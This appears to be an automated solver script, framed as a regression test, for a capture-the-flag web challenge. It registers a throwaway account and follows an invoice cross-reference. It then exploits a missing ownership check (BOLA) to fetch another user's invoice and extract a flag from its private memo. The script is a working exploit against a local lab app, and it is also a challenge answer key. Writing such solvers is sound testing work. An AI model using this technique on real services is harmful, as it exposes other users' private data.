#!/usr/bin/env python3
"""
E3 "Not My Account" — automated solver (regression test).

Intended path, fully automated:
  1. register a throwaway client → the app seeds us with our own invoices;
  2. list OUR invoices via /api/invoices and find the "correction" one whose `related`
     field cites the Finance department's invoice (a non-sequential id we do not own);
  3. request that invoice via /api/invoice/<id> — the object endpoint has no ownership
     check (BOLA), so it returns the invoice including its private `memo`;
  4. read the flag out of the memo.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import json
import re
import secrets
import sys
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")


def make_opener():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()))


def register(opener):
    login = "solver_" + secrets.token_hex(4)
    body = urllib.parse.urlencode({
        "login": login, "display": "Solver QA", "password": "solverpass",
    }).encode()
    # follows the redirect to /app and sets our session cookie in the jar
    opener.open(urllib.request.Request(BASE + "/register", data=body), timeout=15).read()
    return login


def get_json(opener, pathq):
    with opener.open(urllib.request.Request(BASE + pathq), timeout=15) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


def main():
    print(f"[*] target: {BASE}")
    opener = make_opener()

    login = register(opener)
    print(f"[*] registered throwaway client: {login}")

    mine = get_json(opener, "/api/invoices")["invoices"]
    print(f"[*] our kabinet holds {len(mine)} invoices")

    # the breadcrumb: a seeded correction invoice that references another kabinet's invoice
    refs = [i["related"] for i in mine if i.get("related") and 'Корректировка' in i.get('subject', '')]
    if not refs:
        raise SystemExit("[!] no cross-reference found in our own invoices")
    target = refs[0]
    print(f"[+] found reference to a foreign invoice id: {target}")

    # BOLA: fetch an object we do not own — the endpoint never checks ownership
    inv = get_json(opener, "/api/invoice/" + urllib.parse.quote(target))
    print(f"[*] fetched invoice {inv.get('number')} owned by '{inv.get('owner')}' "
          f"(we are '{login}')")

    memo = inv.get("memo") or ""
    m = FLAG_RE.search(memo) or FLAG_RE.search(json.dumps(inv))
    if not m:
        raise SystemExit("[!] invoice fetched but no flag in its memo")
    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
